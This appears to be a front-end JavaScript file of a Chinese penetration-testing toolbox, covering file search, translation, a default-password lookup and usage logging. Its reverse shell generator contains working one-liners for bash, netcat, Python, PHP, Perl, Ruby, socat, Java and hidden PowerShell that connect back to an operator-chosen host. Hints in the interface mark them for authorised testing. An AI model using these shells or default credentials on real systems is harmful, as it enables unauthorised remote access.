    if (status) {
      if (st.backend === 'everything') {
        status.textContent = 'Everything ' + (st.everything_version || '') + ' · 全盘即时搜索';
      } else if (st.preferred_backend === 'everything' && !st.everything_ready) {
        status.textContent = 'Everything 未运行，已回退本地索引' +
          (st.everything_error ? '（' + st.everything_error + '）' : '');
      } else {
        status.textContent = st.building
          ? '正在建立索引… 已收录 ' + (st.entries || 0) + ' 项'
          : (st.scope === 'all' ? '全盘' : '常用目录') + ' · 已索引 ' + (st.entries || 0) + ' 项' +
            (st.built_at ? ' · ' + st.built_at.replace('T', ' ') : '') +
            (st.truncated ? ' · 已达上限，部分目录未收录' : '') +
            (st.error ? ' · ' + st.error : '');
      }
    }
    if (hint) {
      const roots = (st.roots && st.roots.length) ? st.roots : (st.default_roots || []);
      if (st.backend === 'everything') {
        hint.textContent = '由 Everything 索引提供全盘搜索；请保持 Everything 运行。文件名乱码会尝试还原显示';
      } else if (st.preferred_backend === 'everything' && !st.everything_ready) {
        hint.textContent = '点击“启动 Everything”或先运行工具列表中的 Everything；本地索引作为回退';
      } else {
        hint.textContent = st.scope === 'all'
          ? '全盘搜索：所有固定磁盘，跳过 Windows / Program Files / AppData 等系统目录；文件名乱码会尝试还原显示'
          : (roots.length ? '搜索目录：' + roots.join('；') + '；文件名乱码会尝试还原显示' : '尚未配置搜索目录');
      }
    }
  }

  async function loadFileStatus(force) {
    try {
      const st = await B.api.filesStatus();
      Q.files.status = st;
      renderFileStatus();
      if (st.building) {
        clearTimeout(Q.files.poll);
        Q.files.poll = setTimeout(() => {
          if (Q.tab === 'files') loadFileStatus();
        }, 2000);
        if (Q.files.q.trim() && !Q.files.items.length) {
          const list = document.getElementById('qf-results');
          if (list) list.innerHTML = '<div class="quick-empty">索引建立中，稍后自动刷新结果…</div>';
        }
      } else if (Q.files.q.trim()) {
        runFileSearch();
      }
    } catch (e) {
      const status = document.getElementById('qf-status');
      if (status) status.textContent = '索引读取失败：' + e.message;
    }
  }

  let fileTimer = null;
  function scheduleFileSearch() {
    clearTimeout(fileTimer);
    fileTimer = setTimeout(runFileSearch, 260);
  }

  async function runFileSearch() {
    const q = Q.files.q.trim();
    const list = document.getElementById('qf-results');
    if (!list) return;
    if (!q) {
      Q.files.items = [];
      list.innerHTML = '<div class="quick-empty">' + icon('fileSearch') +
        '<div>输入文件名开始搜索；结果可以直接打开或定位到资源管理器。</div></div>';
      return;
    }
    const seq = ++Q.files.seq;
    Q.files.loading = true;
    if (!Q.files.items.length) list.innerHTML = '<div class="quick-empty">正在搜索…</div>';
    try {
      const res = await B.api.filesSearch(q, 60);
      if (seq !== Q.files.seq) return;
      Q.files.items = res.items || [];
      Q.files.status = res.status || Q.files.status;
      renderFileStatus();
      renderFileResults();
    } catch (e) {
      if (seq !== Q.files.seq) return;
      list.innerHTML = '<div class="quick-empty">搜索失败：' + esc(e.message) + '</div>';
    } finally {
      Q.files.loading = false;
    }
  }

  function fileIcon(item) {
    if (item.dir) return icon('folder');
    const ext = String(item.name || '').split('.').pop().toLowerCase();
    if (['exe', 'msi', 'bat', 'cmd', 'ps1', 'jar', 'py', 'sh'].indexOf(ext) >= 0) return icon('terminal');
    if (['png', 'jpg', 'jpeg', 'gif', 'webp', 'svg', 'ico'].indexOf(ext) >= 0) return icon('eye');
    return icon('file');
  }

  function renderFileResults() {
    const list = document.getElementById('qf-results');
    if (!list) return;
    if (!Q.files.items.length) {
      if (Q.files.q.trim()) {
        list.innerHTML = '<div class="quick-empty">没有找到匹配的文件。' +
          '<div class="quick-empty-actions"><button class="ghost-btn small" data-quick-act="file-reindex" type="button">重建索引</button></div></div>';
      }
      return;
    }
    list.innerHTML = Q.files.items.map((item) =>
      '<div class="file-row" data-file-path="' + escAttr(item.path) + '">' +
        '<div class="file-icon">' + fileIcon(item) + '</div>' +
        '<div class="file-main"><div class="file-name">' + esc(item.name) +
          (item.repaired ? '<span class="repair-badge" title="原文件名可能是乱码，这里按 UTF-8/GBK 误读尝试还原显示；磁盘文件未改名">乱码已还原</span>' : '') +
          '</div>' +
          '<div class="file-path mono">' + esc(item.display_path || item.path) + '</div></div>' +
        '<div class="file-meta">' + (item.dir ? '文件夹' : fmtSize(item.size)) +
          '<span class="hint">' + esc(fmtDate(item.mtime)) + '</span></div>' +
        '<div class="file-actions-row">' +
          '<button class="ghost-btn small" data-quick-act="file-open" type="button">' + icon('external') + '打开</button>' +
          '<button class="ghost-btn small" data-quick-act="file-reveal" type="button">' + icon('locate') + '定位</button>' +
          '<button class="icon-btn" data-quick-act="file-copy" type="button" title="复制路径">' + icon('copy') + '</button>' +
        '</div>' +
      '</div>').join('');
  }

  function openFileRoots() {
    const st = Q.files.status || {};
    const defaults = st.default_roots || [];
    let roots = (st.roots && st.roots.length) ? st.roots.slice() : defaults.slice();
    const overlay = modal({
      title: '文件搜索目录',
      subtitle: '只索引下面这些目录，避免全盘扫描',
      size: 'medium',
      body: '<div id="roots-list" class="roots-list"></div>' +
        '<div class="quick-row" style="margin-top:10px"><button class="ghost-btn small" id="roots-add" type="button">' + icon('plus') + '添加目录</button>' +
        '<span class="hint">留空时使用默认目录</span></div>',
      footer: '<button class="ghost-btn" data-cancel type="button">取消</button>' +
        '<button class="primary-btn" data-save type="button">保存并重建索引</button>',
      onMount(el) {
        const list = el.querySelector('#roots-list');
        const draw = () => {
          list.innerHTML = roots.length
            ? roots.map((p, i) => '<div class="root-row"><span class="mono">' + esc(p) + '</span>' +
                '<button class="icon-btn" data-remove="' + i + '" type="button">' + icon('close') + '</button></div>').join('')
            : '<div class="quick-empty">未添加目录，将使用默认目录：' + esc(defaults.join('；')) + '</div>';
          Array.from(list.querySelectorAll('[data-remove]')).forEach((btn) => {
            btn.onclick = () => { roots.splice(Number(btn.dataset.remove), 1); draw(); };
          });
        };
        draw();
        el.querySelector('#roots-add').onclick = async () => {
          try {
            const res = await B.api.dialogFolder({ title: '选择文件搜索目录' });
            if (res && res.path && roots.indexOf(res.path) < 0) { roots.push(res.path); draw(); }
          } catch (e) { toast(e.message, 'error'); }
        };
        el.querySelector('[data-cancel]').onclick = () => closeModal(el);
        el.querySelector('[data-save]').onclick = async () => {
          try {
            await B.api.saveSettings({ filesearch: { roots } });
            closeModal(el);
            toast('搜索目录已保存，正在重建索引…', 'success');
            await B.api.filesReindex();
            loadFileStatus(true);
          } catch (e) { toast(e.message, 'error'); }
        };
      }
    });
    return overlay;
  }

  async function openFile(path, reveal) {
    try {
      await B.api.filesOpen(path, reveal);
      toast(reveal ? '已在资源管理器中定位' : '已打开', 'success');
    } catch (e) {
      toast(e.message, 'error');
    }
  }

  /* ---------------- translation ---------------- */
  function languages() {
    const st = state();
    const list = st && st.data && st.data.translate && st.data.translate.languages;
    return Array.isArray(list) && list.length ? list : [
      { id: 'auto', label: '自动检测' }, { id: 'zh-CN', label: '中文（简体）' },
      { id: 'en', label: '英语' }, { id: 'ja', label: '日语' }, { id: 'ko', label: '韩语' },
      { id: 'ru', label: '俄语' }, { id: 'fr', label: '法语' }, { id: 'de', label: '德语' }
    ];
  }

  function translateHtml() {
    return '<div class="translate-grid">' +
        '<div class="codec-box">' +
          '<div class="quick-row"><select id="qt-from" class="quick-select">' +
            languages().map((l) => '<option value="' + escAttr(l.id) + '"' + (Q.translate.from === l.id ? ' selected' : '') + '>' + esc(l.label) + '</option>').join('') +
          '</select><span class="quick-meta" id="qt-count">0 字</span></div>' +
          '<textarea id="qt-input" class="quick-textarea" spellcheck="false" placeholder="输入要翻译的文本，Ctrl+Enter 开始翻译">' + esc(Q.translate.input) + '</textarea>' +
        '</div>' +
        '<div class="codec-box">' +
          '<div class="quick-row"><select id="qt-to" class="quick-select">' +
            languages().filter((l) => l.id !== 'auto').map((l) => '<option value="' + escAttr(l.id) + '"' + (Q.translate.to === l.id ? ' selected' : '') + '>' + esc(l.label) + '</option>').join('') +
          '</select><span class="quick-meta" id="qt-meta">' + esc(Q.translate.meta || '') + '</span></div>' +
          '<textarea id="qt-output" class="quick-textarea mono" readonly spellcheck="false" placeholder="翻译结果">' + esc(Q.translate.output) + '</textarea>' +
        '</div>' +
      '</div>' +
      '<div class="quick-row" style="margin-top:10px">' +
        '<button class="ghost-btn small" data-quick-act="trans-swap" type="button">' + icon('swap') + '交换</button>' +
        '<button class="primary-btn small" data-quick-act="trans-run" type="button">' + icon('globe') + '翻译</button>' +
        '<button class="ghost-btn small" data-quick-act="trans-copy" type="button">' + icon('copy') + '复制</button>' +
        '<span class="hint">文本会发送至第三方翻译服务（Google / MyMemory，Edge 备用），请勿翻译敏感数据。</span>' +
      '</div>';
  }

  function renderTranslate() {
    const input = document.getElementById('qt-input');
    const output = document.getElementById('qt-output');
    const from = document.getElementById('qt-from');
    const to = document.getElementById('qt-to');
    if (input) input.value = Q.translate.input;
    if (output) output.value = Q.translate.output;
    if (from) from.value = Q.translate.from;
    if (to) to.value = Q.translate.to;
    const count = document.getElementById('qt-count');
    if (count) count.textContent = Q.translate.input.length + ' 字';
    const meta = document.getElementById('qt-meta');
    if (meta) meta.textContent = Q.translate.meta || '';
  }

  async function translateRun() {
    const text = Q.translate.input.trim();
    if (!text) { toast('请输入要翻译的文本', 'error'); return; }
    if (Q.translate.busy) return;
    Q.translate.busy = true;
    const meta = document.getElementById('qt-meta');
    if (meta) meta.textContent = '翻译中…';
    try {
      const res = await B.api.translate({ text, from: Q.translate.from, to: Q.translate.to });
      Q.translate.output = res.text || '';
      Q.translate.detected = res.detected || '';
      Q.translate.meta = (res.provider_label || res.provider || '') + (res.cached ? ' · 缓存' : '') +
        (res.detected ? ' · 检测：' + res.detected : '');
      renderTranslate();
    } catch (e) {
      Q.translate.meta = '';
      const output = document.getElementById('qt-output');
      if (output) output.value = '';
      if (meta) meta.textContent = '';
      toast(e.message, 'error', 6000);
    } finally {
      Q.translate.busy = false;
    }
  }

  function translateSwap() {
    const from = Q.translate.from;
    const to = Q.translate.to;
    if (from === 'auto') {
      Q.translate.from = to;
      Q.translate.to = Q.translate.detected || 'en';
    } else {
      Q.translate.from = to;
      Q.translate.to = from;
    }
    if (Q.translate.from === 'auto') Q.translate.from = 'en';
    if (Q.translate.to === 'auto') Q.translate.to = 'zh-CN';
    const old = Q.translate.input;
    Q.translate.input = Q.translate.output;
    Q.translate.output = old;
    render('translate');
  }

  /* ---------------- default / weak passwords ---------------- */
  function passwordsHtml() {
    const cats = ['all'].concat(Q.passwords.categories || []);
    return '<div class="quick-toolbar">' +
        '<label class="quick-search">' + icon('search') +
          '<input id="qp-search" type="search" value="' + escAttr(Q.passwords.q) + '" placeholder="搜索设备、账号、口令或厂商（空格分隔多关键词）" autocomplete="off">' +
        '</label>' +
      '</div>' +
      '<div class="chip-row" id="qp-cats">' +
        cats.map((c) => '<button class="chip' + (Q.passwords.cat === c ? ' active' : '') + '" data-quick-pwcat="' + escAttr(c) + '" type="button">' +
          esc(c === 'all' ? '全部' : c) + '</button>').join('') +
      '</div>' +
      '<div class="quick-list-head"><span id="qp-count">' + (Q.passwords.loading ? '加载中…' : '') + '</span>' +
        '<span class="hint">公开默认口令参考 · 仅用于已授权测试，不提供自动爆破</span></div>' +
      '<div class="password-list" id="qp-list"></div>' +
      '<p class="hint quick-hint">数据为厂商公开文档和常见弱口令整理，不代表任何真实账户；使用前请确认目标在授权范围内。</p>';
  }

  async function loadPasswords() {
    if (Q.passwords.loading || Q.passwords.loaded) return;
    Q.passwords.loading = true;
    try {
      const res = await fetch('/assets/default_passwords.json', { cache: 'no-store' });
      if (!res.ok) throw new Error('HTTP ' + res.status);
      const data = await res.json();
      Q.passwords.items = Array.isArray(data.items) ? data.items : [];
      Q.passwords.categories = Array.isArray(data.categories) ? data.categories : [];
      Q.passwords.loaded = true;
    } catch (e) {
      toast('加载默认口令数据失败：' + e.message, 'error');
    } finally {
      Q.passwords.loading = false;
      if (Q.tab === 'passwords') {
        renderPasswordsChips();
        renderPasswordList();
      }
    }
  }

  function renderPasswordsChips() {
    const el = document.getElementById('qp-cats');
    if (!el) return;
    const cats = ['all'].concat(Q.passwords.categories || []);
    el.innerHTML = cats.map((c) => '<button class="chip' +
      (Q.passwords.cat === c ? ' active' : '') + '" data-quick-pwcat="' + escAttr(c) +
      '" type="button">' + esc(c === 'all' ? '全部' : c) + '</button>').join('');
  }

  function filteredPasswords() {
    const raw = Q.passwords.q.trim().toLowerCase();
    const terms = raw ? raw.split(/\s+/).filter(Boolean) : [];
    return Q.passwords.items.filter((item) => {
      if (Q.passwords.cat !== 'all' && item.category !== Q.passwords.cat) return false;
      const hay = [item.category, item.device, item.username, item.password, item.note]
        .join('\n').toLowerCase();
      return terms.every((t) => hay.indexOf(t) >= 0);
    });
  }

  function renderPasswordList() {
    const list = document.getElementById('qp-list');
    const count = document.getElementById('qp-count');
    if (!list) return;
    if (Q.passwords.loading && !Q.passwords.loaded) {
      list.innerHTML = '<div class="quick-empty">正在加载默认口令数据…</div>';
      return;
    }
    const items = filteredPasswords();
    if (count) {
      count.textContent = '显示 ' + items.length + ' / ' + Q.passwords.items.length + ' 条' +
        (Q.passwords.q.trim() ? ' · 搜索“' + Q.passwords.q.trim() + '”' : '');
    }
    if (!items.length) {
      list.innerHTML = '<div class="quick-empty">' + icon('key') + '<div>没有匹配的口令条目。</div></div>';
      return;
    }
    list.__items = items;
    list.innerHTML = items.map((item, i) =>
      '<div class="password-row" data-pw-index="' + i + '">' +
        '<div class="pw-main"><div class="pw-device">' + esc(item.device) +
          '<span class="chip tiny">' + esc(item.category) + '</span></div>' +
          '<div class="pw-cred mono"><span>' + esc(item.username || '(空)') + '</span>' +
            '<span class="pw-sep">/</span><span>' + esc(item.password || '(空)') + '</span></div>' +
          (item.note ? '<div class="hint">' + esc(item.note) + '</div>' : '') +
        '</div>' +
        '<div class="pw-actions">' +
          '<button class="ghost-btn small" data-quick-act="pw-user" type="button">账号</button>' +
          '<button class="ghost-btn small" data-quick-act="pw-pass" type="button">口令</button>' +
          '<button class="primary-btn small" data-quick-act="pw-combo" type="button">' + icon('copy') + '复制组合</button>' +
        '</div>' +
      '</div>').join('');
  }

  function passwordCopy(action) {
    const row = action.closest('[data-pw-index]');
    if (!row) return;
    const list = document.getElementById('qp-list');
    const item = list && list.__items ? list.__items[Number(row.dataset.pwIndex)] : null;
    if (!item) return;
    if (action.dataset.quickAct === 'pw-user') copy(item.username || '(空)');
    else if (action.dataset.quickAct === 'pw-pass') copy(item.password || '(空)');
    else copy((item.username || '(空)') + ' / ' + (item.password || '(空)'));
  }

  /* ---------------- reverse shell ---------------- */
  const SHELL_TYPES = [
    ['bash', 'Bash (/dev/tcp)'],
    ['bash196', 'Bash (fd 196)'],
    ['nc', 'netcat -e'],
    ['ncfifo', 'netcat + FIFO'],
    ['python3', 'Python 3'],
    ['php', 'PHP'],
    ['perl', 'Perl'],
    ['ruby', 'Ruby'],
    ['powershell', 'PowerShell'],
    ['powershell_b64', 'PowerShell Base64'],
    ['socat', 'Socat'],
    ['java', 'Java Runtime.exec']
  ];

  // Display-only templates for manual copy. They are never passed to
  // exec/spawn; user input is validated before substitution.
  const SHELL_TEMPLATES = {
    bash: 'bash -i >& /dev/tcp/{ip}/{port} 0>&1',
    bash196: '0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196',
    nc: 'nc -e /bin/sh {ip} {port}',
    ncfifo: 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f',
    python3: 'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\'',
    php: 'php -r \'$sock=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");\'',
    perl: 'perl -e \'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};\'',
    ruby: 'ruby -rsocket -e\'f=TCPSocket.open("{ip}",{port}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\'',
    powershell: 'powershell -NoP -NonI -W Hidden -Exec Bypass -Command "{ps}"',
    powershell_b64: 'powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {b64}',
    socat: 'socat exec:\'bash -li\',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}',
    java: 'Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/{ip}/{port} 0>&1"});'
  };
  const PS_TEMPLATE = "$c=New-Object System.Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()";

  function fillTemplate(template, values) {
    let out = String(template || '');
    Object.keys(values).forEach((key) => {
      out = out.split('{' + key + '}').join(String(values[key]));
    });
    return out;
  }

  function shellHtml() {
    return '<div class="quick-toolbar">' +
        '<input id="rs-ip" class="quick-input" placeholder="LHOST / IP" value="' + escAttr(Q.shell.ip) + '">' +
        '<input id="rs-port" class="quick-input" placeholder="LPORT" value="' + escAttr(Q.shell.port) + '">' +
        '<select id="rs-type" class="quick-select">' +
          SHELL_TYPES.map(([id, label]) => '<option value="' + id + '"' + (Q.shell.type === id ? ' selected' : '') + '>' + esc(label) + '</option>').join('') +
        '</select>' +
        '<button class="primary-btn small" data-quick-act="rs-copy" type="button">' + icon('copy') + '复制命令</button>' +
      '</div>' +
      '<textarea id="rs-output" class="quick-textarea mono" readonly spellcheck="false" placeholder="填写 LHOST/LPORT 后自动生成"></textarea>' +
      '<p class="hint quick-hint">仅用于已获得授权的主机与靶场测试；请确认监听端已在授权范围内。</p>';
  }

  function utf16leToB64(text) {
    const bytes = [];
    for (let i = 0; i < text.length; i += 1) {
      const c = text.charCodeAt(i);
      bytes.push(c & 255, c >> 8);
    }
    let bin = '';
    for (const b of bytes) bin += String.fromCharCode(b);
    return btoa(bin);
  }

  function shellTemplate(type, ip, port) {
    if (type === 'powershell' || type === 'powershell_b64') {
      const ps = fillTemplate(PS_TEMPLATE, { ip, port });
      if (type === 'powershell_b64') return fillTemplate(SHELL_TEMPLATES.powershell_b64, { b64: utf16leToB64(ps) });
      return fillTemplate(SHELL_TEMPLATES.powershell, { ps });
    }
    return fillTemplate(SHELL_TEMPLATES[type] || '', { ip, port });
  }

  function renderShell() {
    const ip = document.getElementById('rs-ip');
    const port = document.getElementById('rs-port');
    const type = document.getElementById('rs-type');
    if (ip) ip.value = Q.shell.ip;
    if (port) port.value = Q.shell.port;
    if (type) type.value = Q.shell.type;
    shellGenerate();
  }

  function shellGenerate() {
    const ip = Q.shell.ip.trim();
    const port = Q.shell.port.trim();
    const out = document.getElementById('rs-output');
    let text = '';
    if (!ip) text = '[提示] 请输入 LHOST / IP';
    else if (!/^[A-Za-z0-9._:-]+$/.test(ip)) text = '[提示] IP / 主机名包含不支持的字符';
    else if (!/^\d+$/.test(port) || Number(port) < 1 || Number(port) > 65535) text = '[提示] 端口需为 1-65535';
    else text = shellTemplate(Q.shell.type, ip, port);
    Q.shell.output = text;
    if (out) out.value = text;
  }

  /* ---------------- usage ---------------- */
  function usageHtml() {
    const st = state();
    const kinds = Q.usage.kinds.length ? Q.usage.kinds : ((st && st.data && st.data.usage_kinds) || []);
    return '<div class="recent-strip" id="qu-recent"></div>' +
      '<div class="quick-toolbar">' +
        '<label class="quick-search">' + icon('search') +
          '<input id="qu-search" type="search" value="' + escAttr(Q.usage.q) + '" placeholder="搜索名称或详情" autocomplete="off">' +
        '</label>' +
        '<button class="ghost-btn small" data-quick-act="usage-csv" type="button">' + icon('download') + '导出 CSV</button>' +
        '<button class="ghost-btn small" data-quick-act="usage-json" type="button">导出 JSON</button>' +
        '<button class="danger-btn small" data-quick-act="usage-clear" type="button">' + icon('trash') + '清空</button>' +
      '</div>' +
      '<div class="chip-row" id="qu-kinds">' +
        '<button class="chip' + (Q.usage.kind === 'all' ? ' active' : '') + '" data-quick-kind="all" type="button">全部</button>' +
        kinds.map((k) => '<button class="chip' + (Q.usage.kind === k.id ? ' active' : '') + '" data-quick-kind="' + escAttr(k.id) + '" type="button">' + esc(k.label || k.id) + '</button>').join('') +
      '</div>' +
      '<div class="quick-list-head"><span id="qu-count">' + (Q.usage.loading ? '加载中…' : '') + '</span>' +
        '<span class="hint">记录保存在本机 data\\usage.jsonl，不记录命令正文与翻译文本</span></div>' +
      '<div class="usage-list" id="qu-list"></div>' +
      '<div class="quick-row" style="justify-content:center;margin-top:10px">' +
        '<button class="ghost-btn small" data-quick-act="usage-more" type="button">加载更多</button></div>';
  }

  function kindClass(kind) {
    if (kind.indexOf('tool') === 0) return 'badge-tool';
    if (kind.indexOf('snippet') === 0) return 'badge-snippet';
    if (kind.indexOf('file') === 0) return 'badge-file';
    if (kind === 'translate') return 'badge-translate';
    return 'badge-system';
  }

  function kindLabel(kind) {
    const found = Q.usage.kinds.find((k) => k.id === kind);
    return found ? found.label : kind;
  }

  function renderUsage() {
    const grid = document.getElementById('grid');
    if (!grid || !B) return;
    grid.className = 'grid usage-grid';
    grid.innerHTML = '<section class="quick-page"><div class="quick-panel">' + usageHtml() + '</div></section>';
    renderRecentStrip();
    loadUsage();
  }

  function renderRecentStrip() {
    const el = document.getElementById('qu-recent');
    const st = state();
    if (!el || !st || !st.data) return;
    const byId = new Map((st.data.tools || []).map((t) => [t.id, t]));
    const tools = (st.data.recent_ids || []).map((id) => byId.get(id)).filter(Boolean).slice(0, 8);
    if (!tools.length) {
      el.innerHTML = '';
      return;
    }
    el.innerHTML = '<div class="recent-title">' + icon('clock') + '<span>最近启动</span>' +
      '<span class="hint">点击打开工具详情</span></div>' +
      '<div class="recent-tools">' +
      tools.map((t) => '<button class="recent-tool" data-recent-tool="' + escAttr(t.id) + '" type="button">' +
        '<span class="recent-dot"></span><span class="recent-name">' + esc(t.name) + '</span>' +
        '<span class="recent-type">' + esc(String(t.type || '').toUpperCase()) + '</span></button>').join('') +
      '</div>';
  }

  async function loadUsage() {
    Q.usage.loading = true;
    const count = document.getElementById('qu-count');
    if (count) count.textContent = '加载中…';
    try {
      const res = await B.api.usage({ limit: Q.usage.limit, kind: Q.usage.kind, q: Q.usage.q });
      Q.usage.items = res.items || [];
      Q.usage.kinds = res.kinds || Q.usage.kinds;
      renderUsageChips();
      renderUsageRows(res);
    } catch (e) {
      const list = document.getElementById('qu-list');
      if (list) list.innerHTML = '<div class="quick-empty">读取失败：' + esc(e.message) + '</div>';
    } finally {
      Q.usage.loading = false;
    }
  }

  function renderUsageChips() {
    const el = document.getElementById('qu-kinds');
    if (!el) return;
    el.innerHTML = '<button class="chip' + (Q.usage.kind === 'all' ? ' active' : '') +
      '" data-quick-kind="all" type="button">全部</button>' +
      Q.usage.kinds.map((k) => '<button class="chip' +
        (Q.usage.kind === k.id ? ' active' : '') + '" data-quick-kind="' + escAttr(k.id) +
        '" type="button">' + esc(k.label || k.id) + '</button>').join('');
  }

  function renderUsageRows(res) {
    const list = document.getElementById('qu-list');
    const count = document.getElementById('qu-count');
    if (!list) return;
    if (count) {
      count.textContent = '当前显示 ' + Q.usage.items.length + ' 条 · 今日 ' +
        ((res && res.today) || 0) + ' 条';
    }
    if (!Q.usage.items.length) {
      list.innerHTML = '<div class="quick-empty">' + icon('clock') + '<div>暂无使用记录。</div></div>';
      return;
    }
    list.innerHTML = Q.usage.items.map((item) =>
      '<div class="usage-row">' +
        '<span class="usage-time">' + esc(String(item.ts || '').replace('T', ' ')) + '</span>' +
        '<span class="usage-badge ' + kindClass(String(item.kind || '')) + '">' + esc(kindLabel(String(item.kind || ''))) + '</span>' +
        '<span class="usage-name">' + esc(item.name || '—') + '</span>' +
        '<span class="usage-detail">' + esc(item.detail || '') + '</span>' +
        '<span class="usage-ok ' + (item.ok === false ? 'bad' : '') + '">' + (item.ok === false ? '失败' : '正常') + '</span>' +
      '</div>').join('');
  }

  /* ---------------- delegated events ---------------- */
  function actionOf(target) {
    const el = target.closest('[data-quick-act]');
    return el ? el : null;
  }

  function onGridClick(e) {
    const tabBtn = e.target.closest('[data-quick-tab]');
    if (tabBtn) { setTab(tabBtn.dataset.quickTab); return; }
    const recent = e.target.closest('[data-recent-tool]');
    if (recent) {
      if (B.openTool) B.openTool(recent.dataset.recentTool);
      return;
    }
    const pwcat = e.target.closest('[data-quick-pwcat]');
    if (pwcat) {
      Q.passwords.cat = pwcat.dataset.quickPwcat;
      render('passwords');
      return;
    }
    const catBtn = e.target.closest('[data-quick-cat]');
    if (catBtn) {
      Q.snippets.cat = catBtn.dataset.quickCat;
      render('snippets');
      return;
    }
    const kindBtn = e.target.closest('[data-quick-kind]');
    if (kindBtn) {
      Q.usage.kind = kindBtn.dataset.quickKind;
      Q.usage.limit = 200;
      renderUsage();
      return;
    }
    const action = actionOf(e.target);
    if (!action) return;
    const act = action.dataset.quickAct;
    const card = action.closest('[data-snippet-id]');
    const id = card ? card.dataset.snippetId : '';
    if (act === 'codec-copy') { copy(Q.codec.output || ''); return; }
    if (act === 'codec-swap') { codecSwap(); return; }
    if (act === 'codec-clear') { Q.codec.input = ''; Q.codec.output = ''; render('codec'); return; }
    if (act === 'snip-copy') { copySnippet(id); return; }
    if (act === 'snip-fav') {
      const item = snippetById(id);
      if (!item) return;
      B.api.saveSnippet(Object.assign({}, item, { favorite: !item.favorite })).then((res) => {
        const idx = Q.snippets.items.findIndex((x) => x.id === res.item.id);
        if (idx >= 0) Q.snippets.items[idx] = res.item;
        render('snippets');
        toast(res.item.favorite ? '已收藏' : '已取消收藏', 'success');
      }).catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'snip-edit') { const item = snippetById(id); if (item) openSnippetEditor(item); return; }
    if (act === 'snip-del') {
      const item = snippetById(id);
      if (!item) return;
      B.confirm('删除片段“' + item.title + '”？', '删除命令片段', true).then((ok) => {
        if (!ok) return;
        B.api.deleteSnippet(id).then(() => {
          Q.snippets.items = Q.snippets.items.filter((x) => x.id !== id);
          render('snippets');
          if (B.onSnippetsChanged) B.onSnippetsChanged();
          toast('已删除', 'success');
        }).catch((err) => toast(err.message, 'error'));
      });
      return;
    }
    if (act === 'snip-add') { openSnippetEditor(null); return; }
    if (act === 'snip-more') { Q.snippets.limit += 120; render('snippets'); return; }
    if (act === 'snip-seed') {
      B.confirm('把内置命令中缺失的条目重新加回片段库？不会覆盖你修改过的条目。', '恢复内置命令').then((ok) => {
        if (!ok) return;
        B.api.seedSnippets().then((res) => {
          toast('已恢复 ' + res.added + ' 条内置命令', 'success');
          return loadSnippets(true);
        }).catch((err) => toast(err.message, 'error'));
      });
      return;
    }
    if (act === 'snip-export') {
      B.api.exportSnippets().then((res) => {
        if (res.cancelled) return;
        toast('已导出 ' + res.count + ' 条到 ' + res.path, 'success', 5000);
      }).catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'snip-import') {
      B.api.importSnippets().then((res) => {
        if (res.cancelled) return;
        toast('已导入 ' + res.added + ' 条', 'success');
        return loadSnippets(true);
      }).catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'file-reindex') {
      B.api.filesReindex().then(() => { toast('正在检查/重建索引…', 'info'); loadFileStatus(true); })
        .catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'file-start-everything') {
      B.api.filesStartEverything().then((st) => {
        Q.files.status = st;
        renderFileStatus();
        if (st.everything_ready) toast('Everything 已连接：' + st.everything_version, 'success');
        else toast(st.everything_error || 'Everything 仍未运行', 'error');
      }).catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'file-roots') { openFileRoots(); return; }
    if (act === 'file-open' || act === 'file-reveal' || act === 'file-copy') {
      const row = action.closest('[data-file-path]');
      const path = row ? row.dataset.filePath : '';
      if (!path) return;
      if (act === 'file-copy') { copy(path); return; }
      openFile(path, act === 'file-reveal');
      return;
    }
    if (act === 'trans-run') { translateRun(); return; }
    if (act === 'trans-swap') { translateSwap(); return; }
    if (act === 'trans-copy') { copy(Q.translate.output || ''); return; }
    if (act === 'pw-user' || act === 'pw-pass' || act === 'pw-combo') { passwordCopy(action); return; }
    if (act === 'rs-copy') { copy(Q.shell.output || ''); return; }
    if (act === 'usage-csv' || act === 'usage-json') {
      B.api.usageExport(act === 'usage-json' ? 'json' : 'csv').then((res) => {
        if (res.cancelled) return;
        toast('已导出 ' + res.count + ' 条记录', 'success');
      }).catch((err) => toast(err.message, 'error'));
      return;
    }
    if (act === 'usage-clear') {
      B.confirm('清空全部使用记录？此操作不可撤销。', '清空使用记录', true).then((ok) => {
        if (!ok) return;
        B.api.usageClear().then((res) => {
          toast('已清空 ' + res.removed + ' 条记录', 'success');
          Q.usage.items = [];
          loadUsage();
        }).catch((err) => toast(err.message, 'error'));
      });
      return;
    }
    if (act === 'usage-more') {
      Q.usage.limit += 200;
      loadUsage();
      return;
    }
  }

  function onGridInput(e) {
    const t = e.target;
    if (t.id === 'qc-input') { Q.codec.input = t.value; scheduleCodec(); return; }
    if (t.id === 'qs-search') { Q.snippets.q = t.value; renderSnippetList(); return; }
    if (t.id === 'qf-search') { Q.files.q = t.value; scheduleFileSearch(); return; }
    if (t.id === 'qt-input') {
      Q.translate.input = t.value;
      const count = document.getElementById('qt-count');
      if (count) count.textContent = t.value.length + ' 字';
      return;
    }
